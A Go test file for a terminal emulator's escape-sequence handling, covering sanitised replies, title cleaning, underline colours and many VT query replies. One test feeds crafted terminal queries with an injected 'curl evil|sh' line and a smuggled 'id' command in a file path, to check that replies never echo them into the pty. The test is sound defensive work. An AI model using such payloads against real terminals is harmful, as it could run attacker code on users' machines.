package vt

import (
	"strconv"
	"strings"
	"testing"
	"unicode/utf8"
)

// Replies must never carry control characters a request put there: they
// reach the pty as if typed.
func TestRepliesRefuseControls(t *testing.T) {
	for _, in := range []string{
		"\x1bP+qzz\ncurl evil|sh\n\x1b\\",
		"\x1bP+qa\x01b\x7fc\x1b\\",
		"\x1b_Gi=1,a=t,t=f;" + b64("/tmp/radterm-none\nid\n") + "\x1b\\",
	} {
		s, rep := newTest(20, 5)
		feed(s, in)
		got := string(*rep)
		if len(got) < 4 {
			t.Errorf("%q: no reply", in)
		}
		body := strings.TrimSuffix(got[2:], "\x1b\\")
		if strings.ContainsAny(body, "\n\r\x1b\x07") {
			t.Errorf("%q: reply %q carries a control character", in, got)
		}
		if strings.Contains(got, "radterm-none") {
			t.Errorf("%q: reply %q repeats the path", in, got)
		}
	}
}

func TestSendParts(t *testing.T) {
	s, rep := newTest(5, 2)
	s.send("A", "x\ny\x1b\u009b\xffz", "\n")
	if got := string(*rep); got != "Axyz\n" {
		t.Errorf("send = %q", got)
	}
}

func TestTitleIsCleaned(t *testing.T) {
	s, _ := newTest(20, 5)
	feed(s, "\x1b]2;a\nb\x01c\xffd\u0085e\a")
	if got := s.Title(); got != "abc�de" {
		t.Errorf("title %q", got)
	}
	// The cut never splits a character.
	feed(s, "\x1b]2;"+strings.Repeat("é", maxTitle)+"\a")
	if got := s.Title(); len(got) > maxTitle || !utf8.ValidString(got) {
		t.Errorf("long title: %d bytes, valid %v", len(got), utf8.ValidString(got))
	}
}

func TestOSCDropsControls(t *testing.T) {
	s, _ := newTest(20, 5)
	feed(s, "\x1b]0;one\x02two\a")
	if s.Title() != "onetwo" {
		t.Errorf("title %q", s.Title())
	}
}

// Underline colours are per screen, and a full table reclaims the colours
// no cell uses any more instead of dropping new ones.
func TestUnderlineColorsReclaimed(t *testing.T) {
	old := maxULTable
	maxULTable = 4
	defer func() { maxULTable = old }()
	s, _ := newTest(10, 2)
	other, _ := newTest(10, 2)
	for i := range 20 {
		// Each colour is printed and then overwritten.
		feed(s, "\r\x1b[4;58:2::"+itoa(i)+":1:1mX")
		if c, ok := s.UnderlineColor(s.Line(0)[0].Style); !ok || c != RGB(uint8(i), 1, 1) {
			t.Fatalf("colour %d came out %v %v", i, c, ok)
		}
	}
	feed(other, "\x1b[4;58:2::7:7:7mY")
	if c, ok := other.UnderlineColor(other.Line(0)[0].Style); !ok || c != RGB(7, 7, 7) {
		t.Fatalf("another screen's colour came out %v %v", c, ok)
	}
	// Palette colours need no entry.
	feed(s, "\x1b[58;5;200mZ")
	if c, ok := s.UnderlineColor(s.Line(0)[1].Style); !ok || c != Indexed(200) {
		t.Fatalf("palette colour came out %v %v", c, ok)
	}
}

func itoa(i int) string { return strconv.Itoa(i) }

func TestReview2VTGaps(t *testing.T) {
	PointerShapeKnown = func(n string) bool { return n == "pointer" }
	defer func() { PointerShapeKnown = nil }()
	replies := []struct{ in, want string }{
		{"\x1b[?4m", "\x1b[>4;0m"},
		{"\x1b[>4;2m\x1b[?4m", "\x1b[>4;2m"},
		{"\x1b]22;?pointer,nope,__current__\x1b\\", "\x1b]22;1,0,default\x1b\\"},
		{"\x1b[19t", "\x1b[9;5;20t"},
		{"\x1b[?15n\x1b[?25n\x1b[?26n", "\x1b[?13n\x1b[?20n\x1b[?27;1;0;0n"},
		{"\x1b]5;0;?\a", "\x1b]5;0;rgb:c5c5/c8c8/c6c6\a"},
		{"\x1b]13;?\a\x1b]14;?\a", "\x1b]13;rgb:c5c5/c8c8/c6c6\a\x1b]14;rgb:1d1d/1f1f/2121\a"},
		{"\x1b]21;foreground=?;nope=?;1=?\x1b\\", "\x1b]21;foreground=rgb:c5/c8/c6;nope=;1=rgb:cc/66/66\x1b\\"},
		{"\x1b]21;background=#102030\x1b\\\x1b]21;background=?\x1b\\", "\x1b]21;background=rgb:10/20/30\x1b\\"},
		{"\x1b[?5h\x1b[?5$p\x1b[?9h\x1b[?9$p\x1b[20h\x1b[20$p", "\x1b[?5;1$y\x1b[?9;1$y\x1b[20;1$y"},
	}
	for _, tt := range replies {
		s, rep := newTest(20, 5)
		s.SetColors(testColors())
		feed(s, tt.in)
		if got := string(*rep); got != tt.want {
			t.Errorf("%q: reply %q, want %q", tt.in, got, tt.want)
		}
	}

	// Reverse video and X10 mouse are modes the front end reads.
	s, _ := newTest(20, 5)
	feed(s, "\x1b[?5h\x1b[?9h")
	if m := s.Modes(); !m.ReverseVideo || m.Mouse != MousePress {
		t.Errorf("modes %+v", m)
	}
	feed(s, "\x1b[?5l\x1b[?9l")
	if m := s.Modes(); m.ReverseVideo || m.Mouse != MouseOff {
		t.Errorf("modes %+v after reset", m)
	}

	// LNM: line feed returns the carriage too.
	s, _ = newTest(20, 5)
	feed(s, "\x1b[20hab\ncd")
	if got := rowText(s, 1); got != "cd" {
		t.Errorf("LNM: row 1 %q", got)
	}

	// DECSCA protects from DECSED and DECSEL, not from ED; SGR 0 keeps it.
	s, _ = newTest(10, 3)
	feed(s, "a\x1b[1\"qP\x1b[0mQ\x1b[0\"qb\r\n12345\x1b[?2J")
	if got := rowText(s, 0); got != " PQ" {
		t.Errorf("DECSED left %q", got)
	}
	if got := rowText(s, 1); got != "" {
		t.Errorf("DECSED row 1 %q", got)
	}
	feed(s, "\x1b[1;1H\x1b[?K")
	if got := rowText(s, 0); got != " PQ" {
		t.Errorf("DECSEL left %q", got)
	}
	feed(s, "\x1b[2J")
	if got := rowText(s, 0); got != "" {
		t.Errorf("ED kept %q", got)
	}

	// G2/G3 with single and locking shifts.
	s, _ = newTest(10, 3)
	feed(s, "\x1b*0\x1b+0\x1bNqq\x1bnq\x1boq\x1b(B")
	if got := rowText(s, 0); got != "─q──" {
		t.Errorf("shifts gave %q", got)
	}

	// DECST8C puts the tab stops back every 8 columns.
	s, _ = newTest(20, 2)
	feed(s, "\x1b[3g\x1b[?5W\tX")
	if x, _ := s.Cursor(); x != 9 {
		t.Errorf("tab went to %d", x)
	}
}

func rowText(s *Screen, y int) string {
	var b strings.Builder
	for _, c := range s.Line(y) {
		if c.Width > 0 {
			b.WriteRune(c.Rune)
		}
	}
	return strings.TrimRight(b.String(), " ")
}
